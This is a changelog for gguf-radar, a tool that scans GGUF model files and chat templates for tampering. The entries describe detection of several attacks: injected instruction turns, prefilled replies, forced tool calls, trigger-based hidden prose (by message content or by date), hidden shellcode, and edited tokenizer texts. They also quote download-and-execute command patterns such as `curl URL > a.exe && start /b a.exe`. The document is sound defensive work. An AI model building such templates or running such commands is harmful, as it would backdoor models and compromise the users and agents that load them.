# Changelog

All notable changes to this project are listed here. The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and versions follow [Semantic Versioning](https://semver.org/).

## [Unreleased]

## [0.2.8] - 2026-12-22

### Added

- `fabricated_turn` reads more places where a template can add an instruction of its own without any test on the content of a message. The finding stays high, and a template with such text gives `SUSPICIOUS` and exit code `2`. The new places are: fixed prose written after the last message and outside the generation prompt, which the model reads as the newest message, also when the template prints the last message through a variable, as `m.content` after `{% set m = messages[-1] %}`; fixed prose in the turn of a message whose role is not `system`, `user` or `assistant`, such as the result of a tool, in any part of the template that a test on the role selects and that can run for such a role, with the test in one of the forms that [How the checks work](docs/how-it-works.md) lists; fixed prose in the turn of the last message, under `loop.last` or another test that is true only there, such as `loop.revindex < 2`; and prose that a turn stores in a variable that the template prints, also through other variables or a list that it joins, whether it adds to the list with `append` or as `parts + ['...']`. A conditional expression in a turn, as in `message.content ~ ('...' if loop.last else '')`, is read as an `if` with two parts. Prose in double quotes counts as prose; only a key of a JSON object and a quoted token of fewer than three words are markup. The check judges the place and not the meaning, and the finding quotes the text for a person to read. A template that writes its own instruction turn after the conversation is flagged for this reason even when it is harmless, and gives `SUSPICIOUS` and exit code `2` where it gave `CLEAN` and exit code `0`. This concerns models for one task and retrieval and tool-use variants of a template, such as the `rag` and `tool_use` templates of Cohere Command R and Command R+, which write such a turn. Only the copy of the Command R+ tool-use template in llama.cpp is on the list of known templates, so it stays `CLEAN`. The original templates in the Cohere repositories on Hugging Face are gated and could not be checked, so it is not known whether their text matches that copy. [Limitations](docs/limitations.md) describes what is not read. Thanks to Nina Mir (@nina-mir) for the report. The conversation ends with the last block that prints a value read from the messages or derived from the content of a message, in one of the forms that [Limitations](docs/limitations.md) lists, as `messages[messages | length - 1].content`, `tail[0].content` after `{% set tail = messages[-1:] %}`, `(messages | reverse | first).content`, `messages | map(attribute='content') | join` or a variable that a loop fills, and in the order in which the template runs, so a loop inside a macro ends it at the call of the macro. The last pass of the loop is told by the attributes of the loop as Jinja defines them and by the tests `defined`, `undefined`, `none`, `true`, `false`, `boolean` and `sameas`, so `loop.nextitem is not defined`, `loop.last is true` and `loop.index == loop.length` count; `sameas` against `none`, `true` or `false` is the test of that name. An index counted from the start selects a fixed early message only in `messages`, in a slice of it that starts at a place counted from the start and steps forward, and in the `list` filter of such a list; in any other list, as `messages[-1:]` or `messages | reverse | list`, the item at index 0 can be the last message. A role read with `message.get('role')` counts as `message.role`. Jinja reads `x['name']` as `x.name` when `x` has no item of that name (`jinja2/sandbox.py`), so an attribute of `loop`, a namespace attribute and a method are read in both forms, as `loop['last']`, `ns['flag']` or `message['get']('role')`. The name in `x['name']` is not a trigger literal of `conditional_logic_bomb` when `x` does not carry the content, directly or through a value derived from it, as in `message['tool_name']`, or when the subscript is called as a method, as in `message.content['startswith']('...')`. When `x` carries the content, as in `{message.content: 1}['name']`, Jinja looks the name up as an item of that value first, so the name stays a trigger literal. The variable of a loop over a list of strings is read as each of its items when the list is written as a literal in the loop or is a variable set once to a list that the evaluator computes, so `{% for x in ['...'] %}{{ x }}{% endfor %}` after the conversation, in the turn of a tool or under a test of the date counts like the string itself; a list computed in the loop itself, as `['...'] | reverse`, is not read.
- New high finding `date_triggered_text`: the test of an `if`, of a conditional expression or of a loop with a filter reads the current date, from `strftime_now`, directly or through a variable, a flag, a namespace attribute or a macro set from it, or through a variable that holds the function itself, and one of its parts writes fixed prose that the others do not. A test counts when it contains such a read; the comparison, test or method around it does not change this. A variable or a flag that the template sets in any part of a test on the date depends on the date as well, as in `{% if strftime_now('%Y') > '2030' %}{% set late = true %}{% endif %}`. Such text appears only on some dates. The template gives `SUSPICIOUS` and exit code `2`. A line with today's date is not reported.
- New high finding `computed_prose`: the template writes prose with three or more words in a row that are in none of its strings, because it computes the text from its constants, for example with `reverse` or by joining single characters. The instruction that the model reads then does not appear in the file as written. The template gives `SUSPICIOUS` and exit code `2`. A computed string longer than the evaluator keeps now gives a `template_analysis_limit` note, which does not change the verdict.
- `hardcoded_url` also reports a web address without a scheme. A network-path reference such as `//host.example/page`, a host name with a port and a path, and an IPv4 address with a port or a path are medium findings, and the template gives `SUSPICIOUS` and exit code `2`. A host name followed by only a path, as in `host.example/page`, is a low finding that does not change the verdict, because a dotted name in code or prose, such as `tool.name/arguments`, has the same form. A host name with a port and no path, as a file and a line in `main.py:42`, is not reported. A host name counts only when its last label is a top-level domain of the root zone list of IANA, which is shipped with its date, or a special-use name such as `.invalid`. A bare host name and an e-mail address are not reported. In each of these forms, the host has the grammar of RFC 3986, section 3.2.2: an IP literal, an IPv4 address or a registered name, which may end in a dot, so `//10.0.0.1/page` and `//10.0.0.1:80/page` are medium findings; userinfo after `//` and a path of `/` alone after a port are read as well. At most 50 findings of one text rule are listed, and a `template_analysis_limit` note gives the number of further places where the rule matched, so a long text of dotted names is scanned in time that grows with its length.
- New note `known_template_turn`: a `fabricated_turn` finding of a template on the list of known templates is a note with the level Info that does not change the verdict. The hints that the listed froggeric templates add to the result of a failed tool call are now shown as such notes. The tool-use template of Cohere Command R+ in llama.cpp, which writes its instruction for the next reply as a system turn after the conversation, is added to the list, which now holds 24 templates. Any change to a listed template gives `fabricated_turn` again.

### Changed

- A test on a key of a message, as in `'thinking' in message` or `'thinking' in messages[-1]`, on a key of content that the same chain of `and` tests proves to be a mapping, or on the `type` of a content part, as in `message.content[0].type == 'thinking'`, is no longer a trigger of `conditional_logic_bomb`, because the application that sends the messages sets keys and types. A comparison of which neither side reads the content, such as a mode of the template tested beside the content, no longer names a trigger either. Official templates whose only finding was such a test now give `CLEAN` and exit code `0` instead of `SUSPICIOUS` and exit code `2`. A search in the content stays a trigger when its test reads the content as `x.content`, `x['content']`, `x.get('content')` or `x['get']('content')` (also the fields `arguments`, `prompt` and `query`), through `map(attribute='content')` or through a value derived from such a read, with any filter, method or operator applied to it. A search over a whole message through `string`, `tojson`, `values()` or `items()`, and a key that the template computes, as `message['con' ~ 'tent']`, are not read as the content. Whether a value is a whole message is decided by the binding that its name refers to, with the scoping of Jinja, and by what a filter returns: a name bound again to the content, with `set`, `with`, a macro parameter or another loop, holds the content, so a test for a string in it stays a trigger, and the items of `messages | map(attribute='content')` are contents, not messages.

### Fixed

- An address whose host is one of the documentation domains that official templates name, as `huggingface.co`, is left out of `hardcoded_url` only when that domain is its host or the host is a name below it. Before, the domain anywhere in the address cleared it, also in the path or the query, as in `https://host.example/huggingface.co`.
- The note `template_analysis_limit` also says when the search for the values that are messages, for the variables that the template prints, for the variables that read the clock or for the macros that the template calls reached its limit of passes.

## [0.2.7] - 2026-12-19

### Added

- Three official chat templates of LiquidAI audio models are added to the list of known templates: d1-Omni-2B, and LFM3-Omni-2B in its first version and in its current version. Each has a branch that tests the type of a content part for `audio_out`, which the check reported as `conditional_logic_bomb` with the verdict `SUSPICIOUS`. A maintainer has read every branch on message content and every place that uses what it sets. In a listed template these branches are `known_template_branch` notes, and any change to the template gives the high finding again.

## [0.2.6] - 2026-12-19

### Added

- New high finding `prefilled_response`: the template writes fixed prose where the model starts its reply, after the assistant role header, for example a sentence inside an opened thinking block. The model reads it as the start of its own answer and continues it. The check reads the generation prompt and, in formats such as Mistral's that end the user turn with `[/INST]`, the text after that marker. Role headers, thinking blocks, channel names and other markup are not prose, and the words of a role header are read from the template itself. The chat templates of ByteDance Seed-OSS and ServiceNow Apriel 1.6 write such a sentence of their own. They are added to the list of known templates, and their prefill is shown as the note `known_template_prefill`. Thanks to Nina Mir (@nina-mir) for the report.

## [0.2.5] - 2026-12-19

### Fixed

- A local scan read padding only in part. It read a gap between two tensors only when the gap was at most 4 MiB, the padding after the header only up to 16 MiB, and the bytes after the last tensor only in their first 4 MiB and last 64 KiB. With a large `general.alignment`, such as 8 MiB or 32 MiB, data in the unread part was not found, and the file was `INCOMPLETE`. A local scan now reads all padding and all bytes after the last tensor, in pieces of 1 MiB, with the same checks as before. A file signature or a system call stub that crosses the border of two pieces is still found. The memory of the check does not grow with the size of the padding. The reason `partly checked` for padding and for the bytes after the last tensor now appears only where a region cannot be read, such as the gap after a tensor of an unknown type. The gap after a tensor without elements is now read too. The anomaly for bytes after the last tensor now says `non-zero` instead of `non-zero sampled`, because all of these bytes are read. Hugging Face scans are unchanged. Thanks to @paisu-supai for the report and the proposed patch.

### Changed

- The check of the merges of a tokenizer tests the other readings of the merges in batches of 65,536 merges. Before, it held the readings of all merges at once, which added up to 24 MiB of arrays and a list of a million integers for a vocabulary at the limits. The findings do not change.

## [0.2.4] - 2026-12-19

### Fixed

- A folder scan found GGUF files only by the extension `.gguf`. A GGUF file under another name was not opened, and a folder with no other file to scan was reported as `CLEAN`. This held for the model store of Ollama, which names every file `sha256-<digest>`. A folder scan now reads the first four bytes of every file and scans each file that starts with `GGUF`, whatever its name. Thanks to @PyThonicsML for the report.

### Changed

- A folder in which no GGUF file and no chat template file is found is now `INCOMPLETE` with exit code `3`, with a note that nothing was scanned. Before, it was `CLEAN` with exit code `0`. A CI job that scans a folder which may hold no model must add `--accept-incomplete`.
- A folder is also `INCOMPLETE` when a file or a subfolder in it cannot be opened, or when it holds more than 100,000 files whose names do not end in `.gguf`. The output names the reason on a line of the folder.
- In a folder scan, a file that several names or links lead to is scanned once as a GGUF file. Before, it was scanned once for each name that ends in `.gguf`. A file with the name of a chat template file that starts with `GGUF` is read as a GGUF file and as a template. Linked folders are read on every supported Python version, each folder once.

## [0.2.3] - 2026-12-19

### Added

- New check of the token texts in `tokenizer.ggml.tokens` against the merges of the same file. The runtime writes these texts for the token ids that the model produces, so an edited text changes the output of a model whose weights are unchanged. In a BPE vocabulary, the two pieces and the result of every merge in `tokenizer.ggml.merges` are tokens, and an edit of a text that a merge names breaks this. The scan reports merges whose pieces or result are not tokens, with the verdict `SUSPICIOUS`. The output names the number of such merges and shows the first ones with their ids, their texts in a safe form and the rule they break. The JSON report has the new field `vocab_findings`. [How the checks work](docs/how-it-works.md#token-texts-and-the-tokenizer) describes the check. It reads only the metadata, so it also runs for files on Hugging Face. SentencePiece, Unigram, WordPiece and other vocabularies without merges are not checked. Thanks to Alexander Izmailov (@yarolig) for the report.

## [0.2.2] - 2026-12-19

### Added

- New critical finding `forced_tool_call`: the generation prompt of the template already contains the opening of a tool call, such as `<tool_call>`, `<function=NAME>`, `<parameter=command>`, `[TOOL_CALLS]` or `{"name":`. The model then only completes a call that the template chose. What opens a tool call is read from the tags that the template itself writes for the tool calls of earlier turns, and from the tool-call formats that llama.cpp reads. Role headers and empty thinking blocks in the generation prompt stay clean.
- New high finding `fabricated_turn`: inside the loop over the messages, the template writes a turn of its own with fixed text, such as a system turn before the first user turn, or adds fixed prose to a user's turn under a test on the place in the conversation or on the tools, such as an `<instruction>` block in the first user turn. A default system prompt that the template writes only when the conversation has none, and fixed text in every user turn, are not reported.
- New critical finding `download_and_execute`: a command downloads a file and runs it in the same list of commands, as in `curl URL > a.exe && start /b a.exe`.
- New high finding `hidden_program_start` for `start /b`, also after a title in quotes or other switches, which runs a program without a window of its own.

### Changed

- `curl` and `wget` with their output redirected to a file, as in `curl URL > a.exe` or `>> a.exe`, now count as `remote_payload_download`, like `curl -o`. Joined short options such as `curl -sLo FILE` count too. Redirections of other descriptors, such as `2>/dev/null`, and the null devices are left out.
- `cmd /c` and `cmd /k` without `.exe`, also written `cmd/c`, now count as `covert_script_poisoning`, like `cmd.exe /c`.

These changes follow the public description of a malicious chat template by JFrog Security Research, [Agent takeout](https://research.jfrog.com/post/agent-akeout-hugging-face-model-delivers-a-ret-and-monero-miner-exclusively-to-agents/) (15 December 2026). Before them, a template built from that description gave only one high finding with the download command, and no finding at all with `cmd /c notepad.exe` or with no command. It now gives `MALICIOUS` in all three forms.

## [0.2.1] - 2026-12-18

### Fixed

- A clean `Q4_K` model could be reported as `SUSPICIOUS` because the bytes left under zero scales by tiny, evenly spread weights are as flat as encrypted data. This happened in an expert tensor of `Huihui-Qwen3-Coder-30B-A3B-Instruct-abliterated.Q4_K_M.gguf`. A flat `Q4_K` window is now reported only when at least one of its blocks cannot have been written by the quantizer of llama.cpp. Under a zero scale, the quantizer leaves a 14 or a 15 in every part of 32 values, or only zeros. The window must also hold a 0 in at least 96 percent of its parts, as such leftovers do and random data does not. Random and encrypted data misses these conditions in 97 percent of windows. Flat windows that meet them are counted in the new field `flat_quantizer_consistent_blocks` and shown as a note, without a change of verdict, because data can be shaped to meet them. [How the checks work](docs/how-it-works.md#zero-scale-blocks) explains the rule and what it costs. Thanks to @J4ck-of-4ll-g4mes for the report (#65).

## [0.2.0] - 2026-12-13

### Changed

This release changes verdicts and exit codes. Read this part before you update a script or a CI job.

- `CLEAN` now has one meaning: every check ran on the whole file and found nothing. Before, a scan that had not read the weights could also say `CLEAN`.
- New verdict `INCOMPLETE`: nothing was found, but a part of the file or of the target was not checked. The output names the part and the reason. The verdict follows from what the scan read, not from the option that was used.
- A scan of a GGUF file on Hugging Face does not download the weights. When nothing is found, its verdict is now `INCOMPLETE` and no longer `CLEAN`. To check a model completely, download the file and scan it on your disk.
- New exit code `3`: no target was flagged and every target could be read, but at least one target is `INCOMPLETE`. A CI job that scans Hugging Face models and expects exit code `0` must add `--accept-incomplete`, or scan the downloaded files.
- A repository in which `--max-files` left GGUF files out is now `INCOMPLETE` with exit code `3`. Before, it was `ERROR` with exit code `1`. `ERROR` now means only that a target could not be read.
- A local file is also `INCOMPLETE` when a part of its padding or of the bytes after the last tensor is longer than the check reads. It is also `INCOMPLETE` when it has a tensor of an unknown type, because the size of such a tensor is not known. Before, such a file could be `CLEAN`. Thanks to @Quaerendir for the report on tensors of an unknown type, and to @paisu-supai for the report on padding that the check does not read.
- [When a scan is incomplete](docs/results.md#when-a-scan-is-incomplete) lists all cases.

### Fixed

- Bytes between the start of the tensor data and the first tensor were not read. They are now checked like the padding between two tensors, and bytes that are not zero there are reported as hidden data.

### Added

- New command `gguf-radar extract-template <model.gguf> [output.txt]` to save the chat template of a model as a text file, so you can read it or compare it with another one.
  - If you don't give an output file, the template is saved in the current folder as `<model>.chat_template.txt`. For example, `Model-Q4_K_M-00001-of-00003.gguf` gives `Model-Q4_K_M.chat_template.txt`.
  - Some models have extra templates, for example one for tool calling. Each one is saved in its own file next to the main one, such as `Model-Q4_K_M.chat_template.tool_use.txt`.
  - Use `--print` to show the template on screen instead of saving it. Hidden control characters are shown in a readable form.
  - Works with local files and with models on Hugging Face. Only the beginning of the file is downloaded, so it is fast even for very large models. If a repository has several GGUF files, the first one is used; pass the link to a specific file to choose another.
  - The template is saved with the same bytes that the model file stores, also when they are not valid UTF-8, and it is never run. The command does not check the template for threats: use `gguf-radar scan` for that.
  - A file that exists is not replaced. If one of the output files exists, nothing is written. Use `--force` to replace files.
  - Besides the main template and `tool_use`, at most 16 extra templates are saved, because a crafted file can hold thousands. Use `--all` to save every template.
  - From Python: `gguf_radar.extract_template.extract()`.
  - Thanks to @vegax87 for the command (#55).
- Option `--skip-weights` for `gguf-radar scan`: a fast check of large local GGUF files that does not read the weights.
  - The header, the chat templates, the tokenizer metadata, the padding and the bytes after the last tensor are still checked.
  - A file in which nothing is found is then `INCOMPLETE`, never `CLEAN`.
  - From Python: `scan_local_gguf(path, inspect_dead_blocks=False)` and `scan_targets(targets, inspect_dead_blocks=False)`.
  - Thanks to @JoshZad for the option (#57).
- Option `--accept-incomplete` for `gguf-radar scan`: the exit code is `0`, not `3`, when the worst verdict is `INCOMPLETE`.
- The JSON report has the new field `not_checked` for every file. It lists the parts that the scan did not check completely, each with a `part`, a `status` and a `reason`. A target has the new field `note`.

## [0.1.9] - 2026-12-04

### Security

- The minimum version of `jinja2` is now 3.1.6, and the minimum version of the development dependency `pytest` is 9.0.3. Older versions that the package allowed before have published advisories. gguf-radar parses chat templates and never renders them, so the Jinja advisories were not reachable through the tool, but an installation could resolve to an affected version. Thanks to @ujjwalD16 for the report in #50.

### Changed

- A CI job installs the lowest version that the package allows for each dependency, runs the tests on them and checks them against the advisory databases. The workflow also runs once a week.

## [0.1.8] - 2026-12-02

### Added

- Padding or extra bytes after the last tensor that hold two or more system call stubs of one convention are reported, for example as `x86-64 syscall stubs`. A stub is a load of the call number into the register of the convention, followed closely by the instruction that enters the kernel. Four conventions are known: x86-64 with `syscall`, 32-bit x86 with `int 0x80`, AArch64 on Linux and AArch64 on macOS. Such code has no file signature, so before, a reverse-shell stager appended to a real GGUF file on Hugging Face gave only `SUSPICIOUS`. Extra bytes after the last tensor with this content now give `MALICIOUS`. Thanks to @rujui7142 for the report in #45 and for the first version of the check in #46.
- A note `template_analysis_limit` says when the evaluator of constant strings stops at its limit on steps or on the total size of the strings, when the data flow of message content stops at its limit of passes, when the search for fixed text in branches stops at its limit of nested statements and macro calls, when a part of a branch writes more prose than the check compares, or when a variable set in a long chain of `elif` parts reads the tests of the earliest parts together and not one by one. Before, the analysis stopped without a word, and strings after that point were not checked. The note does not change the verdict.

### Changed

- Identical notes of one template are merged into one note. The new field `count` of a template finding says how many notes it stands for, and the output of `scan` prints the number. Findings of other levels are not merged.

### Security

- A branch on the content of a message is graded by what its parts write. When one part writes prose that does not come from the messages and that the other parts do not write, as an injected instruction does, the `conditional_logic_bomb` finding has the level HIGH and gives `SUSPICIOUS`, also when the test reaches the content through a derived value, through a conditional expression or through a comparison with a number. When the parts differ only in markup, such as the tokens of a role or an empty thinking block, or in which message text they write, the finding stays a note and does not change the verdict. The fixed text of a part includes strings computed from constants, the text of a macro that the part calls, the text that `join`, `replace`, `default` and `format` add, and text that the part stores in a variable that the template prints. Fixed text with three or more words counts as prose, and shorter text, such as a role, a heading or a label, counts as markup. A markup token with a letter directly on both sides does not split the text, and words joined by hyphens count as separate words. A part that writes more prose than the check compares is graded as writing prose that the other parts do not write. All 83 chat templates of llama.cpp and the chat templates of the models in the `Clean models` workflow keep their verdicts.
- A variable that the template sets inside a part of a branch whose test looks for a string in the content, such as a flag or a counter, is followed as derived from the content. A later branch that reads it is graded in the same way.
- The guard for the system message ends when the guarded branch sets the namespace attribute that holds the message again, or calls a method on the message or on the list that holds it, as `messages.pop(0)` does. Before, such a branch hid a test on another message completely.

## [0.1.7] - 2026-12-02

### Added

- A tensor whose data does not lie completely inside the file gets the anomaly `Tensor data outside the file` and the verdict `SUSPICIOUS`, whatever its type. Before, such a tensor of a type without a block layout or of an unknown type was not reported, and one of a type with a layout made the scan fail. The check needs only the tensor table, so it also runs on Hugging Face.
- Every block format of llama.cpp at commit `9c003a97` now has a layout: `Q4_1`, `Q5_1`, `Q8_1`, `Q8_K`, `Q1_0`, `Q2_0`, `TQ1_0`, `TQ2_0`, `MXFP4` and `NVFP4` were added. The scan reads every tensor of these formats, and `sanitize` clears their unused bits. The layouts follow the block structs and the dequantizers of llama.cpp, and what each quantizer writes for weights of zero counts as empty.
- The layouts describe unused bits, not only unused bytes. The scan now counts, and `sanitize` clears, the sub-scales of a `Q2_K`, `Q4_K` or `Q5_K` block whose `d` is zero, the minimums of a block whose `dmin` is zero, the values under a sub-scale that stands for zero in the K formats, `IQ4_XS` and `NVFP4`, the 3-bit sub-scales of an `IQ1_M` block whose scale is zero, and the second code for zero in `MXFP4` and `NVFP4`. Blocks whose scale `d` is not zero but that hold such data are counted in the new field `partly_unused_data_blocks`, and the output of `scan` prints a note. The count does not change the verdict.
- The flatness test covers `Q5_0` and `Q5_K`, and in `Q3_K` and `Q6_K` all bits of the values. In these formats it measures how evenly the whole values are spread, after it puts them together from their two fields as the dequantizer does. The limit was set from the ordinary blocks of clean files and from random bytes, and none of the clean files that were tested is reported by it.

### Changed

- The [limitations](docs/limitations.md) page now states each limit as a class: what is not covered, why, and what you can do about it, such as running `sanitize`, using `compare-template` or reading the template. It no longer gives exact thresholds whose only use is to stay below them, and [How the checks work](docs/how-it-works.md) describes the tests without them. It also explains why the rows of UNUSED tokens are not judged, and it says that `sanitize` keeps the decoded weights equal for the dequantizer of llama.cpp on the CPU.

### Fixed

- The logo in the README was invisible when the GitHub theme was light and the system theme was dark. The README now uses one logo that is readable on light and dark backgrounds.

### Security

- The template check follows the content of a message through variables, `set` and `with` blocks, namespace attributes, loop variables and macro parameters, also through filters and slices, and it treats a conditional expression as a branch. A loop variable, a macro parameter and a `with` variable count only inside their own block. A test that reaches the content only through such a derived value, a conditional expression, or a comparison of the content with a number, as in a test of the length, gives a `conditional_logic_bomb` note with the level INFO. The note lists the strings and numbers that the test looks for and says that the test reaches the content through a derived value, also when the test names the content directly, as a test of the length does. It does not change the verdict, because official templates of several vendors use such tests for documented switches, and the check cannot yet tell a switch from a trigger by what the branch writes. Only an `if` whose own test names the content and contains a string literal that is not a common structural word keeps the level HIGH and its description. A test whose string comes from a variable or from a computed expression without such a literal of its own gives a note as well. Text that an expression only adds to the content and the names of tests, filters and attributes that filters such as `selectattr` and `map` take are not counted as triggers. The content of a message that a branch selects as the system message by its role is not followed, unless the branch binds the name of that message again.
- Strings that a template builds from constants only are computed by a small evaluator of GGUF Radar and checked like written text. It knows `~`, `+`, `%`, slices, the filters `join`, `replace`, `reverse`, `lower`, `upper`, `trim`, `format` and `string`, the string methods of the same names, and variables that the template sets once. The template is still never rendered, and the evaluator has limits on its steps and on the length of the strings. A command that is split over two variables that are set once, as in `{{ a }} {{ b }}`, now keeps its full level, and the description of such a finding says that the text is computed.
- The command patterns also read the text as cmd and a POSIX shell read it, without the carets, the empty pairs of quotes and the backslashes before letters that these shells remove. This applies to every command, not only to `reg`, so `ty^pe`, `c^url` and `c''url` are recognised. A finding shows the text as the template writes it and says how it was read. A Bash network path whose host or port is the output of a command, as in `$(...)` or between backticks, is recognised as well.

## [0.1.6] - 2026-12-01

### Added

- `gguf_radar.unused_tokens.extract_unused_rows` returns the raw bytes of the embedding rows of the tokens of type UNUSED of a local file, by token id. llama.cpp matches only control, user-defined and unknown tokens as exact strings, so in most files no text gives an UNUSED token, and its row is loaded but not read while the model reads its input. This is not true in every case. For some values of `tokenizer.ggml.pre`, among them the Llama 3 family, llama.cpp takes a word that is in the vocabulary as one token without the merges, whatever its type. In a model without a separate `output.weight`, the rows of `token_embd.weight` also score the next token, so data in them can change what the model does. The function does not judge the rows and changes no verdict. A file with more than 1,048,576 token types is refused with `ValueError`. Thanks to @rujui7142 for #31.
- A check that finds a BPE tokenizer that contradicts its own token types. When a token of type UNUSED is a single character, is produced by a merge or is a piece of a merge, the file gets one anomaly that starts with `Tokenizer conflict:` and says that the token is inconsistent with the merges, and the verdict `SUSPICIOUS`. For the values of `tokenizer.ggml.pre` for which llama.cpp sets `ignore_merges`, an UNUSED token that is a run of ASCII capital letters followed by a run of lowercase ASCII letters is reported too, because llama.cpp can take it as one word. For `gemma4`, `granite-embed-multi-311m` and `mmbert`, an UNUSED token of only newlines is reported. Other whole words are not checked, because that needs the split patterns of each pre-tokenizer. The check reads only the metadata, so it also runs for files on Hugging Face, and it is skipped when no token has the type UNUSED. On real model files of Qwen3, LFM2, OLMo 2, Llama 3.2 and other models, it gives no anomaly. Thanks to @rujui7142 for #31.
- The work of this check is limited. The parser does not keep the tokenizer arrays during a scan. The check reads the token types and the merges in pieces and keeps only the ids and texts of the UNUSED tokens. It checks a BPE file with UNUSED tokens only up to 1,048,576 tokens, 1,048,576 merges, 262,144 UNUSED tokens and 4,194,304 characters in their texts. A file beyond a limit gets the anomaly `Tokenizer arrays not checked completely` and the verdict `SUSPICIOUS`. On a crafted file with 9,999,999 tokens and merges, a scan peaked at 76 MB of memory instead of 1,475 MB, and for a file at all four limits the check added about 55 MB to the peak. The field `tokenizer_arrays` of the parser report is filled only when the parser keeps arrays in full, and the new field `unused_tokens` holds the ids of the UNUSED tokens and the result of the check. `tests/test_performance.py` scans a file with 2,000,000 tokens and merges and a file at the limits in a child process with a limit on its memory.

### Changed

- The release tag is created by a workflow. When `main` receives a new version, the `Tag release` workflow tags the merge commit and starts the `Release` workflow. The upload to PyPI still waits for the maintainer's approval.

## [0.1.5] - 2026-11-30

### Security

- Strings that a test on message content only requires to be absent, such as `'took '` in `'took ' not in content`, are no longer listed as trigger words of `conditional_logic_bomb`, unless the `if` has an `elif` or `else` part, which runs when the string is present. `not`, `not in`, `!=`, `and` and `or` are followed, so double negations and De Morgan forms are read correctly. The finding and the verdict do not change. The description of a finding changes only where such a string is left out of the list `trigger literal(s): [...]`, which happens only for an `if` without `elif` or `else` parts, and no sentence was added to any description. Every finding in the JSON report now has the keys `trigger_literals`, `absent_literals`, `branch_text` and `known_template`, which are empty for findings of other categories, so stored reports gain these fields. The printed output shows the strings and the text below a finding of this kind. `branch_text` holds up to 200 characters of the fixed text written in the branch itself, with the text of `elif` and `else` parts labelled. `compare-template` compares findings by severity, category and description, as before, and ignores the new fields.
- A short list of known community templates, matched by the SHA-256 hash of the whole template text, in `src/gguf_radar/known_templates.py`. It holds 18 templates: the 16 template files of `froggeric/Qwen-Fixed-Chat-Templates` from v17 to v22.2 at revision `855bffc`, and the chat template of NVIDIA Nemotron Nano v2 in the version of the NVIDIA repository and in the copy in llama.cpp. A template is listed only when the only effect of its reported branches is a warning inside the tool response, an empty thinking block that switches reasoning off for one reply, or a documented switch of the vendor. froggeric v15 and v16 are not listed, because they write text in the voice of the assistant at the start of its reply. Every reported branch in the listed templates, and every place that uses what the branch sets, is described next to the list. For a listed template, these branches give the new note `known_template_branch` instead of `conditional_logic_bomb`, and they do not change the verdict. All other findings apply in full. Only CRLF line ends and one trailing newline more or less are accepted as differences, so a modified copy stays `SUSPICIOUS`. `scripts/known_template_hashes.py` checks the hashes against the upstream files. On the two files of the report, the unmodified v21.3 template in `nerun/OxCoder-9B-i1-MTP-GGUF` now gives `CLEAN` with a note, and the copy in `peculiar-ragdoll/Nail-Qwen3.6-35B-A3B-GGUF-MTP`, which has a system prompt added to the template, stays `SUSPICIOUS`. Thanks to @nerun for the report in #25.
- Scanning and `sanitize` cover named chat templates. A GGUF file can hold `tokenizer.chat_template.<name>` next to the default template, and llama.cpp uses a named template when a request needs it or when the default is empty. Before, `scan` read only the default key, so a payload in `tokenizer.chat_template.tool_use` gave `CLEAN`, and `sanitize` left the named keys in the file. Thanks to @agentik-os for the report in #21 and to @shiwng for the fix in #23.

### Changed

- The findings of every analyzed chat template are reported. Each finding has a new field `template_key` with the key of its template, and the printed findings name it. The result has a new field `template_key` with the key of the template with the highest risk score. The verdict is still the one of the worst finding. No field was renamed or removed.
- The templates of a GGUF file are collected by one function, `gguf_template_texts`, which `compare-template` uses as well. `compare-template` now keeps a named template called `default` apart from the real default template, so the named one no longer replaces it.
- `scan` reads the object form of `chat_template` in `tokenizer_config.json`, a mapping from names to templates, as it already read the list form. A list item without a name is read too.
- `sanitize --replace-template` writes the new text under `tokenizer.chat_template`, adds the key if the file had none, and removes all named templates. `--strip-template` removes the default and all named templates. Both options also remove the array `tokenizer.chat_templates`, so it never lists a name without a template. The summary lists the removed keys in the new fields `named_templates_removed` and `template_names_removed`.
- The default template and the template named `tool_use` are the two that llama.cpp reads, so a scan always analyzes them. A file that holds thousands of named templates or a very long template cannot make a scan slow, because the work is limited. Besides these two, a scan analyzes at most 16 named templates with at most 1,048,576 characters in total, and of any template it analyzes the first 1,048,576 characters. A file beyond a limit gets the finding `too_many_chat_templates` or `chat_template_too_large` and the verdict `SUSPICIOUS`. The fingerprint is still that of the whole template.
- In `tokenizer_config.json`, the template named `default` is the default template, and two entries with the same name, or a nameless entry whose position equals another name, no longer replace each other. The Transformers library uses the last entry of a repeated name, and other runtimes may use the first, so every entry named `default` or `tool_use` is always analyzed, up to 4 entries for each name. For a name with more entries, the first 3 and the last one are analyzed, and the entries in between count against the limits for the other templates.
- The scan of a repository and of a directory reads the files `additional_chat_templates/<name>.jinja`, which version 5 of the Transformers library loads as named templates. The files `default.jinja` and `file.jinja` set the default template in that library, and llama.cpp asks for `tool_use`, so these three files are always read. Of the other files, at most 16 are read, and a folder with more files gets the finding `too_many_chat_templates`. Their findings name the key `chat_template.<name>`, or `chat_template` for `default.jinja` and `file.jinja`. Only regular files are read, so a directory named `x.jinja` is skipped, and a file in the folder that is also found by the directory scan is scanned once.
- A local file that is not a regular file, such as a symbolic link to `/dev/zero` or a named pipe, gives `ERROR` in `scan`, `compare-template` and `sanitize`, and does not exhaust memory or wait forever. A `.jinja` template file is read up to 4 MiB, and a JSON template file up to 16 MiB, in a local scan and in a scan of a repository alike. A longer file gets the finding `chat_template_too_large` and the verdict `SUSPICIOUS`, so a payload after the limit is not reported as `CLEAN`. The list file of `scan -l`, the replacement template of `sanitize` and a local base file of `compare-template` are read only if they are regular files, so a named pipe gives an error and does not wait forever. Files are opened in binary mode on Windows, and the tests run on Windows in CI.
- `tests/test_performance.py` has scan-time tests for a file with many metadata entries and named templates, a file with a tensor section of 48 MB and templates at and beyond the limits. The tests of the limits compare a scan with the limits to a scan without them. The other tests use bounds that are several times the time on a development machine.
- The reading of a template list or mapping in a JSON file is bounded. Only the first three and the last entry named `default`, the first three and the last entry named `tool_use`, and the first 16 other entries are kept, and all other entries are counted in one `too_many_chat_templates` finding without storing their text. The time to read such a file grows in proportion to the number of entries. The JSON limit is 16 MiB, because 16 MiB of small objects need about 500 MB of memory while they are parsed.

## [0.1.4] - 2026-11-29

### Added

